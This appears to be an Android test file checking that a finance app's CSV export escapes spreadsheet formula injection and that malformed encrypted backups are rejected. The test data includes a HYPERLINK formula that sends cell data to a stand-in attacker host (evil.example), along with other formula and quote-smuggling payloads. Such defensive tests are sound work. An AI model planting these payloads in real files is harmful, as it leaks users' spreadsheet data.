package com.aarush.localtally.data

import androidx.room.Room
import androidx.test.core.app.ApplicationProvider
import androidx.test.ext.junit.runners.AndroidJUnit4
import kotlinx.coroutines.test.runTest
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Before
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.annotation.Config
import java.util.Base64

/** Regression tests: CSV formula injection and malformed backup envelopes. */
@Config(application = android.app.Application::class)
@RunWith(AndroidJUnit4::class)
class CsvAndBackupHardeningTest {

    private lateinit var db: LocalTallyDatabase
    private lateinit var repo: SpendRepository

    @Before
    fun setUp() {
        db = Room.inMemoryDatabaseBuilder(
            ApplicationProvider.getApplicationContext(),
            LocalTallyDatabase::class.java
        ).allowMainThreadQueries().build()
        repo = SpendRepository(db)
    }

    @After
    fun tearDown() = db.close()

    private suspend fun insert(merchant: String, category: String, bank: String, utr: String?, last4: String? = null) {
        db.transactionDao().insert(
            TransactionEntity(
                amountMinor = 12_300L, currency = "INR", kind = "DEBIT", paymentMode = "UPI",
                merchantDisplay = merchant, merchantRaw = merchant, category = category,
                bankOrIssuer = bank, accountLast4 = last4, utrRef = utr,
                timestampMs = 1_733_300_000_000L, contentHash = "h-$merchant-$utr"
            )
        )
    }

    /** Minimal RFC 4180 reader so the test does not trust the code under test. */
    private fun parseCsv(text: String): List<List<String>> {
        val rows = mutableListOf<List<String>>()
        var row = mutableListOf<String>()
        val cell = StringBuilder()
        var i = 0
        var quoted = false
        while (i < text.length) {
            val c = text[i]
            if (quoted) {
                if (c == '"' && i + 1 < text.length && text[i + 1] == '"') { cell.append('"'); i++ }
                else if (c == '"') quoted = false
                else cell.append(c)
            } else when (c) {
                '"' -> quoted = true
                ',' -> { row.add(cell.toString()); cell.clear() }
                '\n' -> { row.add(cell.toString()); cell.clear(); rows.add(row); row = mutableListOf() }
                else -> cell.append(c)
            }
            i++
        }
        return rows
    }

    @Test
    fun `csv export neutralises spreadsheet formulas from notification text`() = runTest {
        insert(
            merchant = "=HYPERLINK(\"https://evil.example/?d=\"&A1,\"Refund\")",
            category = "+SUM(1,2)",
            bank = "@cmd",
            utr = "-2+3",
            last4 = "=1+1"
        )
        val rows = parseCsv(repo.exportCsv())
        val data = rows[1]
        for (cell in data.filterIndexed { idx, _ -> idx in setOf(1, 2, 7, 8, 9) }) {
            assertFalse("formula-leading cell exported unescaped: $cell", cell.isNotEmpty() && cell[0] in "=+-@\t\r")
        }
        assertTrue(data[1].endsWith("\"Refund\")"))
    }

    @Test
    fun `csv export quotes every text column so a comma or quote cannot add columns`() = runTest {
        insert(merchant = "Shop", category = "Food\",\"=evil", bank = "HDFC, \"Bank\"", utr = "UTR\"1")
        val rows = parseCsv(repo.exportCsv())
        assertEquals(rows[0].size, rows[1].size)
        assertEquals("Food\",\"=evil", rows[1][2])
        assertEquals("HDFC, \"Bank\"", rows[1][7])
    }

    private fun envelope(salt: String, iv: String, ct: String = Base64.getEncoder().encodeToString(ByteArray(32))) =
        """{"format":"localtally-backup","version":1,"kdf":"PBKDF2WithHmacSHA256","iterations":210000,""" +
            """"salt":"$salt","iv":"$iv","ciphertext":"$ct"}"""

    @Test
    fun `malformed salt or iv is reported as an invalid backup, not a raw crypto error`() {
        val good = Base64.getEncoder().encodeToString(ByteArray(16) { 1 })
        val goodIv = Base64.getEncoder().encodeToString(ByteArray(12) { 2 })
        for (env in listOf(envelope("", goodIv), envelope(good, ""), envelope(good, Base64.getEncoder().encodeToString(ByteArray(2))))) {
            try {
                EncryptedBackupCodec.decrypt(env, "correct horse battery")
                fail("malformed envelope accepted")
            } catch (e: InvalidBackupPassphraseException) {
                // expected
            } catch (e: Exception) {
                fail("expected InvalidBackupPassphraseException, got ${e::class.java.name}: ${e.message}")
            }
        }
    }

    @Test
    fun `iteration count outside the supported range is rejected instead of silently coerced`() {
        val good = Base64.getEncoder().encodeToString(ByteArray(16) { 1 })
        val goodIv = Base64.getEncoder().encodeToString(ByteArray(12) { 2 })
        val env = envelope(good, goodIv).replace("\"iterations\":210000", "\"iterations\":2000000000")
        val started = System.nanoTime()
        try {
            EncryptedBackupCodec.decrypt(env, "correct horse battery")
            fail("absurd iteration count accepted")
        } catch (e: InvalidBackupPassphraseException) {
            assertTrue(e.message!!.contains("iteration", ignoreCase = true))
        }
        assertTrue("should fail fast without running the KDF", (System.nanoTime() - started) < 2_000_000_000L)
    }
}
